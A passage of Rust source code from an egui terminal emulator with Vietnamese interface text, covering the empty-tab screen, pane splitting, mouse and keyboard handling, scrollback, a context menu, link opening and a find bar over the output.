        let mut reopen = false;
        let last_closed = self.closed.last().map(|c| c.name.clone().unwrap_or_else(|| c.profile.name.clone()));
        let others: Vec<(String, String)> = list.iter().filter(|pr| pr.key != self.default_profile).map(|pr| (pr.key.clone(), pr.name.clone())).collect();
        let title = if self.popped.is_empty() { crate::i18n::t("Không có terminal nào đang mở") } else { crate::i18n::t("Các tab đang mở trong cửa sổ riêng") };
        crate::kit::empty_state(ui, p, "terminal", RichText::new(title).size(16.0).family(crate::theme::semibold()).color(p.fg), crate::i18n::t("Mở một shell mới để bắt đầu (Ctrl+Shift+T)."), |ui| {
            if ui.add(crate::kit::primary(crate::i18n::tf(format!("Mở {default_name}")), p).min_size(egui::vec2(0.0, 30.0))).clicked() {
                open = Some(self.default_profile.clone());
            }
            if !others.is_empty() {
                ui.add_space(8.0);
                ui.horizontal_wrapped(|ui| {
                    // Centred under the main button.
                    let (pad, gap) = (ui.spacing().button_padding.x * 2.0, ui.spacing().item_spacing.x);
                    let font = egui::TextStyle::Button.resolve(ui.style());
                    let w = others.iter().map(|(_, n)| ui.fonts_mut(|f| f.layout_no_wrap(n.clone(), font.clone(), p.fg).size().x) + pad + gap).sum::<f32>() - gap;
                    ui.add_space(((ui.available_width() - w) / 2.0).max(0.0));
                    for (id, name) in &others {
                        if ui.add(egui::Button::new(RichText::new(name).color(p.fg)).min_size(egui::vec2(0.0, 30.0))).clicked() {
                            open = Some(id.clone());
                        }
                    }
                });
            }
            if let Some(last) = &last_closed {
                ui.add_space(8.0);
                if crate::kit::btn(ui, p, "history", &crate::i18n::tf(format!("Mở lại tab vừa đóng: {last}"))).clicked() {
                    reopen = true;
                }
            }
        });
        if let Some(id) = open {
            let dir = self.embedded.clone().unwrap_or_else(Self::home);
            self.new_tab(ctx, &id, dir);
        } else if reopen {
            self.reopen_closed(ctx);
        }
    }

    /// Splits the active tab: a new shell like it opens beside it (`side`) or below it.
    fn split_active(&mut self, ctx: &egui::Context, side: bool) {
        let Some(t) = self.tabs.get(self.active) else { return };
        let (old, prof, cwd) = (t.id, t.profile.clone(), t.cur_dir());
        if let Some(sp) = self.split.as_mut().filter(|s| s.0 == old || s.1 == old) {
            sp.2 = side;
            return;
        }
        if self.spawn_profile(ctx, prof, cwd) {
            self.split = Some((old, self.tabs[self.active].id, side));
            self.split_ratio = 0.5;
        }
    }

    /// One terminal: its grid in `rect`, mouse and keys. Returns (restart asked, has focus).
    /// `mirror`: broadcast input is on and this pane's keys also go to that tab.
    #[allow(clippy::too_many_arguments)]
    fn pane(&mut self, ui: &mut egui::Ui, p: &Palette, ctx: &egui::Context, idx: usize, rect: egui::Rect, want_focus: bool, mirror: Option<usize>) -> (bool, bool) {
        let mut sent: Vec<Sent> = vec![];
        let mut held: Option<String> = None;
        let warn = self.paste_warn;
        // A popped-out tab's window has only its own paste question; the main window's dialogs
        // never take its keys (nor the other way round).
        let in_popup = self.in_popup;
        let modal = if in_popup {
            self.paste_ask.as_ref().is_some_and(|a| a.tab == self.tabs[idx].id)
        } else {
            self.modal_open() || self.keys_taken
        };
        let split_on = self.split.is_some_and(|(a, b, _)| a == self.tabs[idx].id || b == self.tabs[idx].id);
        let broadcast = self.broadcast;
        let ctx = ctx.clone();
        // The pane has its own colors: everything in it uses this palette.
        let tp = colors().palette(p);
        let p = &tp;
        let (bg, fg) = (p.bg, p.fg);
        ui.painter().rect_filled(rect, 0.0, bg);
        let font = egui::FontId::monospace(self.font);
        add_read_fonts(&ctx);
        let (cw, rh) = ui.fonts_mut(|f| (f.glyph_width(&font, 'M'), f.row_height(&font)));
        // Rows of whole pixels from a whole pixel on: the lines are evenly spaced, and frames and
        // backgrounds of neighbouring rows meet.
        let ppp = ctx.pixels_per_point();
        let rh = whole_px(rh, ppp);
        let pad = egui::vec2(14.0, 10.0);
        let area = rect.shrink2(pad);
        let area = egui::Rect::from_min_max(egui::pos2((area.left() * ppp).round() / ppp, (area.top() * ppp).round() / ppp), area.max);
        let rows = ((area.height() / rh).floor() as u16).max(2);
        let cols = ((area.width() / cw).floor() as u16).max(10);
        let mut zoom_step = 0;
        let res = {
            let t = &mut self.tabs[idx];
            t.resize(rows, cols);
            let id = egui::Id::NULL.with(("term", t.id));
            let resp = ui.interact(area.expand2(pad), id, egui::Sense::click_and_drag());
            if (want_focus && self.find.as_ref().is_none_or(|f| !f.focus)) || resp.clicked() || resp.drag_started() {
                resp.request_focus();
            }
            let focused = resp.has_focus();
            if focused {
                ui.memory_mut(|m| m.set_focus_lock_filter(id, egui::EventFilter { tab: true, horizontal_arrows: true, vertical_arrows: true, escape: true }));
            }
            let cell_at = |pos: egui::Pos2| {
                let r = ((pos.y - area.top()) / rh).floor().clamp(0.0, (rows - 1) as f32) as u16;
                let c = ((pos.x - area.left()) / cw).floor().clamp(0.0, (cols - 1) as f32) as u16;
                (r, c)
            };
            // A program that asked for the mouse (vim with mouse=a, htop, lazygit, fzf) gets the
            // left and middle clicks, drags and the wheel; with Shift held the mouse selects text
            // as usual. The right button keeps the menu.
            let (mmode, menc) = {
                let g = t.parser.lock().unwrap();
                (g.screen().mouse_protocol_mode(), g.screen().mouse_protocol_encoding())
            };
            let shift = ui.input(|i| i.modifiers.shift);
            let mouse_app = !t.done.load(Ordering::SeqCst) && !modal && mmode != vt100::MouseProtocolMode::None && (t.mouse.is_some() || !shift);
            if mouse_app {
                let motion = matches!(mmode, vt100::MouseProtocolMode::ButtonMotion | vt100::MouseProtocolMode::AnyMotion);
                let release = mmode != vt100::MouseProtocolMode::Press;
                let mut out: Vec<u8> = vec![];
                for e in ui.input(|i| i.events.clone()) {
                    match e {
                        egui::Event::PointerButton { pos, button, pressed, modifiers: m } => {
                            let b = match button {
                                egui::PointerButton::Primary => MOUSE_LEFT,
                                egui::PointerButton::Middle => MOUSE_MIDDLE,
                                _ => continue,
                            };
                            let (r, c) = cell_at(pos);
                            if pressed {
                                if t.mouse.is_none() && resp.hovered() {
                                    t.mouse = Some((b, (r, c)));
                                    out.extend(mouse_report(menc, b, m.alt, m.ctrl, r, c, true).unwrap_or_default());
                                }
                            } else if t.mouse.is_some_and(|x| x.0 == b) {
                                t.mouse = None;
                                if release {
                                    out.extend(mouse_report(menc, b, m.alt, m.ctrl, r, c, false).unwrap_or_default());
                                }
                            }
                        }
                        egui::Event::PointerMoved(pos) if motion => {
                            if let Some((b, last)) = t.mouse {
                                let cell = cell_at(pos);
                                if cell != last {
                                    t.mouse = Some((b, cell));
                                    let m = ui.input(|i| i.modifiers);
                                    out.extend(mouse_report(menc, b + MOUSE_MOTION, m.alt, m.ctrl, cell.0, cell.1, true).unwrap_or_default());
                                }
                            }
                        }
                        _ => {}
                    }
                }
                // The button went up where no release reached us (outside the window): let go.
                if let Some((b, (r, c))) = t.mouse.filter(|_| !ui.input(|i| i.pointer.any_down())) {
                    t.mouse = None;
                    if release {
                        out.extend(mouse_report(menc, b, false, false, r, c, false).unwrap_or_default());
                    }
                }
                if !out.is_empty() {
                    t.sel = None;
                    scroll_to_bottom(t);
                    t.send(&out);
                }
            } else {
                t.mouse = None;
            }
            // Mouse selection, kept in absolute lines (see Session::sel).
            let top = {
                let g = t.parser.lock().unwrap();
                g.callbacks().top(g.screen())
            };
            let abs = |(r, c): (u16, u16)| (top + r as usize, c);
            let mut sel_done = false;
            if mouse_app {
                // The program has the mouse: no selection.
            } else if resp.drag_started() {
                if let Some(pos) = resp.interact_pointer_pos() {
                    let c = abs(cell_at(pos));
                    // With Shift the selection there is grows (or shrinks) to the pointer.
                    t.sel = Some(t.sel.filter(|_| shift).map_or((c, c), |s| extend_sel(s, c)));
                }
            } else if resp.dragged() {
                if let Some(pos) = resp.interact_pointer_pos() {
                    // Dragged past the top or bottom edge: the view scrolls along, a line a frame.
                    let step = drag_scroll_step(pos.y, area.top(), area.bottom());
                    let top = if step != 0 {
                        let mut g = t.parser.lock().unwrap();
                        if !g.screen().alternate_screen() {
                            let cur = g.screen().scrollback();
                            g.screen_mut().set_scrollback((cur as i64 + step as i64).max(0) as usize);
                            // Frames only while there is more to scroll.
                            if g.screen().scrollback() != cur {
                                ctx.request_repaint_after(std::time::Duration::from_millis(30));
                            }
                        }
                        g.callbacks().top(g.screen())
                    } else {
                        top
                    };
                    let (r, c) = cell_at(pos);
                    if let Some(s) = t.sel.as_mut() {
                        s.1 = (top + r as usize, c);
                    }
                }
            } else if resp.clicked() {
                // Shift+click: the selection up to there.
                match (t.sel.filter(|_| shift), resp.interact_pointer_pos()) {
                    (Some(s), Some(pos)) => {
                        t.sel = Some(extend_sel(s, abs(cell_at(pos))));
                        sel_done = true;
                    }
                    _ => t.sel = None,
                }
            }
            if resp.drag_stopped() {
                sel_done = true;
            }
            if !mouse_app && (resp.double_clicked() || resp.triple_clicked()) {
                if let Some(pos) = resp.interact_pointer_pos() {
                    let (r, c) = cell_at(pos);
                    let g = t.parser.lock().unwrap();
                    let s = g.screen();
                    let line = top + r as usize;
                    let picked = if resp.triple_clicked() {
                        // The whole row, and the rows it wrapped into / from.
                        let (mut a, mut b) = (r, r);
                        while a > 0 && s.row_wrapped(a - 1) {
                            a -= 1;
                        }
                        while b + 1 < rows && s.row_wrapped(b) {
                            b += 1;
                        }
                        Some(((top + a as usize, 0), (top + b as usize, cols - 1)))
                    } else {
                        word_bounds(s, r, c).map(|(a, b)| ((line, a), (line, b)))
                    };
                    drop(g);
                    if let Some(sel) = picked {
                        t.sel = Some(sel);
                        sel_done = true;
                    }
                }
            }
            // Copy on select (a setting): the text goes to the clipboard as the mouse lets go.
            if sel_done && self.copy_on_select {
                if let Some(text) = t.selected_text() {
                    ctx.copy_text(text);
                }
            }
            // Right click: a menu (copy, paste, select all, last output, find, clear, split).
            let mut menu = None;
            if resp.secondary_clicked() {
                resp.request_focus();
            }
            {
                let has_sel = t.has_sel();
                let has_last = last_output_block(t.parser.lock().unwrap().callbacks()).is_some();
                let split_keys = if self.embedded.is_none() { "Alt+Shift+D" } else { "" };
                let snip_keys = if self.embedded.is_none() { "Ctrl+Shift+P" } else { "" };
                resp.context_menu(|ui| {
                    ui.set_min_width(230.0);
                    let item = |ui: &mut egui::Ui, on: bool, text: &str, keys: &str| {
                        ui.add_enabled(on, egui::Button::new(text).shortcut_text(keys).min_size(egui::vec2(0.0, 24.0))).clicked()
                    };
                    if item(ui, has_sel, crate::i18n::t("Sao chép"), "Ctrl+Shift+C") {
                        menu = Some(PaneMenu::Copy);
                    }
                    if item(ui, true, crate::i18n::t("Dán"), "Ctrl+Shift+V") {
                        menu = Some(PaneMenu::Paste);
                    }
                    if item(ui, true, crate::i18n::t("Chọn tất cả"), "Ctrl+Shift+A") {
                        menu = Some(PaneMenu::SelectAll);
                    }
                    ui.separator();
                    if item(ui, has_last, crate::i18n::t("Sao chép output lệnh cuối"), "") {
                        menu = Some(PaneMenu::CopyLast);
                    }
                    if item(ui, true, crate::i18n::t("Tìm trong output"), "Ctrl+Shift+F") {
                        menu = Some(PaneMenu::Find);
                    }
                    if item(ui, true, crate::i18n::t("Xoá màn hình"), "") {
                        menu = Some(PaneMenu::Clear);
                    }
                    if item(ui, true, crate::i18n::t("Lưu output ra file…"), "") {
                        menu = Some(PaneMenu::Export);
                    }
                    // The snippet palette and the split live in the main window.
                    if !in_popup && item(ui, true, crate::i18n::t("Đoạn lệnh đã lưu…"), snip_keys) {
                        menu = Some(PaneMenu::Snippets);
                    }
                    if !in_popup {
                        ui.separator();
                        if item(ui, true, crate::i18n::t("Chia dọc — cạnh nhau"), split_keys) {
                            menu = Some(PaneMenu::Split(true));
                        }
                        if item(ui, true, crate::i18n::t("Chia ngang — trên dưới"), "") {
                            menu = Some(PaneMenu::Split(false));
                        }
                    }
                    if split_on {
                        let label = if broadcast { crate::i18n::t("Tắt gửi phím tới cả hai khung") } else { crate::i18n::t("Gửi phím tới cả hai khung") };
                        if item(ui, true, label, "") {
                            menu = Some(PaneMenu::Broadcast);
                        }
                    }
                    if menu.is_some() {
                        ui.close();
                    }
                });
            }
            match menu {
                Some(PaneMenu::Copy) => {
                    if let Some(s) = t.selected_text() {
                        ctx.copy_text(s);
                        t.sel = None;
                    }
                }
                Some(PaneMenu::Paste) => ctx.send_viewport_cmd(egui::ViewportCommand::RequestPaste),
                Some(PaneMenu::SelectAll) => select_all(t),
                Some(PaneMenu::CopyLast) => copy_last_output(&ctx, t),
                Some(PaneMenu::Find) => {
                    let f = self.find.get_or_insert_with(Find::default);
                    f.focus = true;
                    f.searched = None;
                }
                Some(PaneMenu::Clear) => {
                    clear_tab(&ctx, t);
                    self.want_focus = true;
                }
                Some(PaneMenu::Split(side)) => self.menu_split = Some(side),
                Some(PaneMenu::Export) => self.export = Some(t.id),
                Some(PaneMenu::Snippets) => self.snips = Some(SnipPalette { focus: true, ..Default::default() }),
                Some(PaneMenu::Broadcast) => {
                    self.broadcast = !self.broadcast;
                    self.want_focus = true;
                }
                None => {}
            }
            // Ctrl+wheel: the font size, like Windows Terminal (saved once the pane is drawn).
            // The pane's whole area, also under the scrollbar, the pill and the block buttons:
            // those are widgets of their own and take the hover.
            let over = resp.contains_pointer() && !modal;
            if over {
                let (acc, step) = wheel_zoom(self.zoom_acc, ui.input(|i| i.zoom_delta()));
                self.zoom_acc = acc;
                zoom_step = step;
            }
            // Wheel: scrollback, or arrow keys in full-screen apps (less, vim, htop).
            if over {
                let dy = ui.input(|i| i.smooth_scroll_delta.y);
                if dy != 0.0 {
                    let (acc, lines) = wheel_lines(self.scroll_acc, dy, rh);
                    self.scroll_acc = acc;
                    if lines != 0 && mouse_app {
                        // The program scrolls itself: wheel notches at the pointer's cell.
                        let (r, c) = ui.input(|i| i.pointer.hover_pos()).map(cell_at).unwrap_or((0, 0));
                        let m = ui.input(|i| i.modifiers);
                        let one = mouse_report(menc, if lines > 0 { WHEEL_UP } else { WHEEL_DOWN }, m.alt, m.ctrl, r, c, true).unwrap_or_default();
                        t.send(&one.repeat(lines.unsigned_abs().min(5) as usize));
                    } else if lines != 0 {
                        let mut p = t.parser.lock().unwrap();
                        if p.screen().alternate_screen() {
                            let app = p.screen().application_cursor();
                            drop(p);
                            let key: &[u8] = match (lines > 0, app) {
                                (true, true) => b"\x1bOA",
                                (true, false) => b"\x1b[A",
                                (false, true) => b"\x1bOB",
                                (false, false) => b"\x1b[B",
                            };
                            for _ in 0..lines.unsigned_abs().min(10) {
                                t.send(key);
                            }
                        } else {
                            let cur = p.screen().scrollback() as i32;
                            p.screen_mut().set_scrollback((cur + lines).max(0) as usize);
                        }
                    }
                }
            }
            // The shell ended: Enter starts it again (like the button on the notice).
            let mut restart = false;
            if focused && !modal {
                // Jump between commands: Ctrl+Shift+Up / Down.
                for (k, up) in [(egui::Key::ArrowUp, true), (egui::Key::ArrowDown, false)] {
                    if ui.input_mut(|i| i.consume_key(egui::Modifiers::CTRL | egui::Modifiers::SHIFT, k)) {
                        jump_block(t, up);
                    }
                }
                if t.done.load(Ordering::SeqCst) && ui.input_mut(|i| i.consume_key(egui::Modifiers::NONE, egui::Key::Enter)) {
                    restart = true;
                }
                let (s, h) = keyboard(ui, t, &ctx, warn);
                sent = s;
                held = h;
            }
            // Draw.
            let mut block_act = None;
            let mut to_bottom = false;
            let mut bar_to = None;
            let done = t.done.load(Ordering::SeqCst);
            {
                let guard = t.parser.lock().unwrap();
                let s = guard.screen();
                let sel = t.sel.and_then(|sel| sel_visible(sel, guard.callbacks().top(s), s.size().0.get(), s.size().1.get()));
                let grid = Grid::new(ui, area, cw, rh, &font);
                draw_grid(&grid, s, ansi_colors(p.dark), fg, bg, sel, p.sel);
                // The matches are the active tab's: never drawn over the other half of a split.
                if let Some((f, re)) = self.find.as_ref().filter(|f| !f.hits.is_empty() && idx == self.active).and_then(|f| Some((f, f.re.as_ref()?))) {
                    // Highlight the matches on screen; the current line's stronger. Lines are
                    // compared as absolute ones (hits count from the oldest line kept then).
                    let first = guard.callbacks().dropped + line_of_top(s);
                    for r in 0..s.size().0.get() {
                        let Some(line) = (first + r as usize).checked_sub(f.base) else { continue };
                        if f.hits.binary_search(&line).is_err() {
                            continue;
                        }
                        let current = f.hits.get(f.cur) == Some(&line);
                        for (col, w) in row_match_cells(s, r, re) {
                            let rr = egui::Rect::from_min_size(egui::pos2(area.left() + col as f32 * cw, area.top() + r as f32 * rh), egui::vec2(w as f32 * cw, rh));
                            ui.painter().rect_filled(rr, 2.0, Color32::from_rgba_unmultiplied(0xf2, 0xc0, 0x37, if current { 150 } else { 70 }));
                        }
                    }
                }
                if !s.alternate_screen() {
                    block_act = blocks_overlay(ui, p, s, guard.callbacks(), area, cw, rh, t.id, !in_popup);
                }
                let (cr, cc) = s.cursor_position();
                if !s.hide_cursor() && s.scrollback() == 0 && !done {
                    let under = s.cell(cr, cc);
                    // On a wide character the cursor covers both its cells.
                    let n = if under.is_some_and(|c| c.is_wide()) { 2 } else { 1 };
                    let r = grid.rect(grid.px(cr, cc, n));
                    // Blinks only while the window has the keyboard: no repaints in the background.
                    let win = ctx.input(|i| i.focused);
                    let blink = !win || (ui.input(|i| i.time) * 1.9) as i64 % 2 == 0;
                    if focused {
                        if blink {
                            // Opaque: the character under it is drawn again in the background's colour.
                            let block = crate::kit::mix(bg, fg, 0.75);
                            ui.painter().rect_filled(r, 1.0, block);
                            if let Some(c) = under {
                                grid.glyph(c.contents(), cr, cc, n, (bg, c.bold(), c.italic()), block);
                            }
                        }
                        if win {
                            ctx.request_repaint_after(std::time::Duration::from_millis(530));
                        }
                    } else {
                        ui.painter().rect_stroke(r, 1.0, egui::Stroke::new(1.0, fg.gamma_multiply(0.6)), egui::StrokeKind::Inside);
                    }
                }
                if !s.alternate_screen() && s.scrollback_len() > 0 {
                    let find = self.find.as_ref().filter(|_| idx == self.active);
                    bar_to = scroll_bar(ui, p, rect, s, guard.callbacks(), find, t.id, &mut self.bar_grab);
                }
                if s.scrollback() > 0 {
                    // Scrolled back: a pill that says how far, and a click on it goes to the end.
                    let label = crate::i18n::tf(format!("↑ lùi {} dòng · bấm để về cuối", s.scrollback()));
                    let at = egui::pos2(rect.right() - 16.0, rect.top() + 12.0);
                    let mut galley = ui.painter().layout_no_wrap(label, egui::FontId::proportional(12.0), Color32::WHITE);
                    // A narrow half of a split: only the count, so the pill stays inside the pane.
                    if galley.size().x + 48.0 > rect.width() {
                        galley = ui.painter().layout_no_wrap(format!("↑ {}", s.scrollback()), egui::FontId::proportional(12.0), Color32::WHITE);
                    }
                    let r = egui::Rect::from_min_size(at - egui::vec2(galley.size().x + 16.0, 0.0), galley.size() + egui::vec2(16.0, 8.0));
                    let pr = ui.interact(r, egui::Id::NULL.with(("term-sb-pill", t.id)), egui::Sense::click()).on_hover_cursor(egui::CursorIcon::PointingHand).on_hover_text(crate::i18n::t("Về cuối (Ctrl+Shift+End)"));
                    ui.painter().rect_filled(r, 6.0, Color32::from_black_alpha(if pr.hovered() { 210 } else { 170 }));
                    ui.painter().galley(r.min + egui::vec2(8.0, 4.0), galley, Color32::WHITE);
                    to_bottom = pr.clicked();
                }
            }
            if let Some(n) = bar_to {
                let mut g = t.parser.lock().unwrap();
                if g.screen().scrollback() != n {
                    g.screen_mut().set_scrollback(n);
                    ctx.request_repaint();
                }
            }
            if to_bottom {
                scroll_to_bottom(t);
                resp.request_focus();
            }
            // Links: URLs and file paths (path:line:col) under the pointer; Ctrl+click opens.
            if let Some(h) = ui.input(|i| i.pointer.hover_pos()).filter(|h| area.contains(*h)) {
                let (r, c) = cell_at(h);
                let cwd = t.shown_dir();
                let link = {
                    let g = t.parser.lock().unwrap();
                    if g.screen().alternate_screen() { None } else { link_at_cell(g.screen(), r, c, &cwd, g.callbacks().wsl.as_deref()) }
                };
                if let Some((parts, link)) = link {
                    let ctrl = ui.input(|i| i.modifiers.command);
                    let col = if ctrl { p.accent } else { p.fg3 };
                    for (row, c0, c1) in parts {
                        let y = area.top() + (row as f32 + 1.0) * rh - 1.5;
                        let x = |c: u16| area.left() + c as f32 * cw;
                        ui.painter().hline(x(c0)..=x(c1), y, egui::Stroke::new(1.0, col));
                    }
                    if ctrl {
                        ui.ctx().set_cursor_icon(egui::CursorIcon::PointingHand);
                    }
                    let tip = match &link {
                        Link::Url(_) => crate::i18n::t("Ctrl+bấm để mở trong trình duyệt"),
                        Link::File(..) => crate::i18n::t("Ctrl+bấm để mở trong Code"),
                    };
                    let resp = resp.clone().on_hover_text_at_pointer(tip);
                    if ctrl && resp.clicked() {
                        match link {
                            Link::Url(u) => { ctx.open_url(egui::OpenUrl::new_tab(u)); }
                            Link::File(pth, l, cc) => { ctx.data_mut(|d| d.insert_temp(egui::Id::NULL.with("open-in-code"), (pth, l, cc))); }
                        }
                    }
                }
            }
            match block_act {
                Some(BlockAct::CopyCmd(c)) => {
                    ctx.copy_text(c);
                    crate::kit::toast(&ctx, crate::kit::Kind::Ok, crate::i18n::t("Đã sao chép lệnh"));
                }
                Some(BlockAct::CopyOut(i)) => {
                    let text = block_output(t, i);
                    let n = text.lines().count();
                    ctx.copy_text(text);
                    crate::kit::toast(&ctx, crate::kit::Kind::Ok, crate::i18n::tf(format!("Đã sao chép {n} dòng output")));
                }
                Some(BlockAct::Rerun(c, trusted)) => {
                    rerun(&ctx, t, &c, trusted);
                    resp.request_focus();
                }
                Some(BlockAct::Save(c)) => self.snips = Some(SnipPalette::with_command(&c)),
                Some(BlockAct::Show(i)) => select_block(t, i),
                None => {}
            }
            if done {
                // How it ended (a non-zero code says it failed), and how to start it again; fits
                // a narrow half of a split.
                let msg = match t.exit_code() {
                    Some(c) if c != 0 => crate::i18n::tf(format!("Tiến trình đã kết thúc (mã {c}).")),
                    _ => crate::i18n::t("Tiến trình đã kết thúc.").to_string(),
                };
                // "Close tab" only where it leaves room for the message.
                let can_close = !in_popup && rect.width() > 420.0;
                let w = (rect.width() - 24.0).clamp(120.0, 480.0);
                let r = egui::Rect::from_center_size(egui::pos2(rect.center().x, rect.bottom() - 42.0), egui::vec2(w, 46.0));
                let mut child = ui.new_child(egui::UiBuilder::new().max_rect(r).layout(egui::Layout::top_down(egui::Align::Center)));
                egui::Frame::new().fill(p.bg2).stroke(egui::Stroke::new(1.0, p.border)).corner_radius(8).inner_margin(egui::Margin::symmetric(12, 6)).show(&mut child, |ui| {
                    // The button first (from the right), the message cut to what is left.
                    ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                        if crate::kit::btn(ui, p, "refresh", crate::i18n::t("Chạy lại")).on_hover_text(crate::i18n::t("Hoặc nhấn Enter trong khung này")).clicked() {
                            restart = true;
                        }
                        if can_close && crate::kit::btn(ui, p, "x", crate::i18n::t("Đóng tab")).clicked() {
                            self.close_req = Some(t.id);
                            ctx.request_repaint();
                        }
                        ui.with_layout(egui::Layout::left_to_right(egui::Align::Center), |ui| {
                            ui.add(egui::Label::new(RichText::new(msg).color(p.fg2)).truncate());
                        });
                    });
                });
            }
            (restart, focused)
        };
        if zoom_step != 0 {
            let f = font_step(self.font, zoom_step);
            if f != self.font {
                self.font = f;
                self.persist(Changed::Font);
                // The grid was laid out with the old size this frame.
                ctx.request_repaint();
            }
        }
        if let Some(text) = held {
            let mirror = mirror.filter(|&o| o != idx).and_then(|o| self.tabs.get(o)).map(|t| t.id);
            self.paste_ask = Some(PasteAsk { tab: self.tabs[idx].id, mirror, text, dont_ask: false });
        }
        // Broadcast input: the same keys to the other half of the split.
        if let Some(o) = mirror.filter(|&o| o != idx && o < self.tabs.len()) {
            let other = &mut self.tabs[o];
            if !other.done.load(Ordering::SeqCst) {
                for s in sent {
                    scroll_to_bottom(other);
                    match s {
                        Sent::Bytes(b) => {
                            if b == b"\r" {
                                enter_mark(other);
                            }
                            other.send(&b);
                        }
                        Sent::Paste(text) => other.paste(&text),
                    }
                }
            }
        }
        res
    }

    /// The find bar over the output: matching lines, previous/next (Enter, Shift+Enter), case
    /// (Alt+C), regular expression (Alt+R), the number of matches.
    fn find_bar(&mut self, ui: &mut egui::Ui, p: &Palette) {
        let Some(t) = self.tabs.get(self.active) else { return };
        let Some(f) = self.find.as_mut() else { return };
        let mut close = false;
        let mut step: i32 = 0;
        crate::kit::toolbar_frame(p).show(ui, |ui| {
            ui.horizontal(|ui| {
                crate::icons::show(ui, "search", 14.0, p.fg3);
                // Narrow window or split: the field gives way so the buttons and the count stay in view.
                let fw = find_field_width(ui.available_width());
                let field = egui::Id::NULL.with(("term-find-field", self.in_popup));
                if ui.memory(|m| m.has_focus(field)) {
                    // Taken before the field sees them, with the letter Alt+C / Alt+R would type.
                    ui.input_mut(|i| {
                        let (c, r) = (i.consume_key(egui::Modifiers::ALT, egui::Key::C), i.consume_key(egui::Modifiers::ALT, egui::Key::R));
                        if c || r {
                            i.events.retain(|e| !matches!(e, egui::Event::Text(_)));
                            f.case ^= c;
                            f.regex ^= r;
                        }
                    });
                }
                let mut edit = egui::TextEdit::singleline(&mut f.query).id(field).hint_text(if f.regex { crate::i18n::t("Biểu thức chính quy, vd. error|warn") } else { crate::i18n::t("Tìm trong output") }).desired_width(fw).min_size(egui::vec2(0.0, 24.0)).align(egui::Align2::LEFT_CENTER);
                if f.regex {
                    edit = edit.font(egui::TextStyle::Monospace);
                }
                if f.error.is_some() {
                    edit = edit.text_color(crate::kit::bad_text(p));
                }
                let r = ui.add(edit);
                if std::mem::take(&mut f.focus) {
                    r.request_focus();
                }
                if r.has_focus() {
                    let (enter, shift) = ui.input(|i| (i.key_pressed(egui::Key::Enter), i.modifiers.shift));
                    if enter {
                        step = if shift { -1 } else { 1 };
                        r.request_focus();
                    }
                } else if r.lost_focus() && ui.input(|i| i.key_pressed(egui::Key::Enter)) {
                    step = if ui.input(|i| i.modifiers.shift) { -1 } else { 1 };
                    r.request_focus();
                }
                // egui takes the focus away on Esc before the field is drawn. The key is used up here:
                // the shell, focused again this frame, must not get it.
                if (r.has_focus() || r.lost_focus()) && ui.input_mut(|i| i.consume_key(egui::Modifiers::NONE, egui::Key::Escape)) {
                    close = true;
                }
                // The same two toggles as Code's find bar (a funnel said "filter", not "match case").
                for (on, label, tip) in [(&mut f.case, "Aa", crate::i18n::t("Phân biệt hoa/thường (Alt+C)")), (&mut f.regex, ".*", crate::i18n::t("Biểu thức chính quy (Alt+R)"))] {
                    if ui.add(egui::Button::new(RichText::new(label).monospace().size(11.0)).selected(*on).min_size(egui::vec2(28.0, 24.0))).on_hover_text(tip).clicked() {
                        *on = !*on;
                    }
                }
                let label = if f.query.is_empty() {
                    RichText::new("")
                } else if f.error.is_some() {
                    RichText::new(crate::i18n::t("Biểu thức lỗi")).color(crate::kit::bad_text(p))
                } else if f.hits.is_empty() {
                    RichText::new(crate::i18n::t("Không có kết quả")).color(p.fg2)
                } else {
                    RichText::new(crate::i18n::tf(format!("{} / {} dòng · {} kết quả", f.cur + 1, f.hits.len(), f.count))).color(p.fg2)
                };
                let lr = ui.label(label.size(12.0));
                if let Some(e) = &f.error {
                    lr.on_hover_text(e.as_str());
                }
                if crate::kit::icon_btn(ui, p, "chevron-up", crate::i18n::t("Kết quả trước (Shift+Enter)")).clicked() {
                    step = -1;
                }
                if crate::kit::icon_btn(ui, p, "chevron-down", crate::i18n::t("Kết quả sau (Enter)")).clicked() {
                    step = 1;
                }
                ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                    if crate::kit::icon_btn(ui, p, "x", crate::i18n::t("Đóng (Esc)")).clicked() {
                        close = true;
                    }
                });
            });
        });
        if close {
            // The view stays at the match, to read or copy around it; typing goes back to the end.
            self.find = None;
            self.want_focus = true;
            return;
        }
        // Search again when the query or its options change or new output arrived.
        let mut g = t.parser.lock().unwrap();
        let stamp = find_stamp(&mut g);
        let key = (f.query.clone(), f.case, f.regex, stamp);
        if f.searched.as_ref() != Some(&key) {
            let new_query = f.hits.is_empty() || f.searched.as_ref().is_none_or(|k| k.0 != f.query || k.1 != f.case || k.2 != f.regex);
            // The current match as an absolute line: lines dropping off a full scrollback shift
            // every hit's number, and the current one must stay on the same text.
            let prev = f.hits.get(f.cur).map(|l| l + f.base);
            f.base = g.callbacks().dropped;
            match find_regex(&f.query, f.case, f.regex) {
                Ok(Some(re)) => {
                    let lines = all_lines(&mut g);
                    (f.hits, f.count) = search_lines(&lines, &re);
                    f.re = Some(re);
                    f.error = None;
                }
                Ok(None) => {
                    (f.hits, f.count, f.re, f.error) = (vec![], 0, None, None);
                }
                Err(e) => {
                    (f.hits, f.count, f.re, f.error) = (vec![], 0, None, Some(e));
                }
            }
            f.searched = Some(key);
            if new_query && !f.hits.is_empty() {
                // Start from the newest match, like a terminal's search.
                f.cur = f.hits.len() - 1;
                step = 0;
                reveal(&mut g, f.hits[f.cur]);
            } else if let Some(prev) = prev {
                f.cur = follow_hit(&f.hits, f.base, prev);
            }
            f.cur = f.cur.min(f.hits.len().saturating_sub(1));
        }
        if step != 0 && !f.hits.is_empty() {
            let n = f.hits.len() as i32;
            f.cur = ((f.cur as i32 + step).rem_euclid(n)) as usize;
            reveal(&mut g, f.hits[f.cur]);
        }
    }

    fn toolbar(&mut self, ui: &mut egui::Ui, p: &Palette, ctx: &egui::Context) {
        /// Space under the tabs, which the active tab is drawn through.
        const STRIP_BOTTOM: i8 = 6;
        // Tabs to close (ids): this one, the others, the ones to its right.
        let mut close: Option<Vec<u64>> = None;
        let mut moved: Option<(usize, i32)> = None;
        let mut dup: Option<usize> = None;
        let mut reopen = false;
        let n_tabs = self.tabs.len();
        let all_ids: Vec<u64> = self.tabs.iter().map(|t| t.id).collect();
        let n_closed = self.closed.len();
        // This machine's console host reads whole key records (every tab has the same host).
        let key_records = self.tabs.iter().chain(self.popped.iter().map(|q| &q.tab)).any(|t| t.parser.lock().unwrap().callbacks().win32_input);
        let mut new: Option<String> = None;
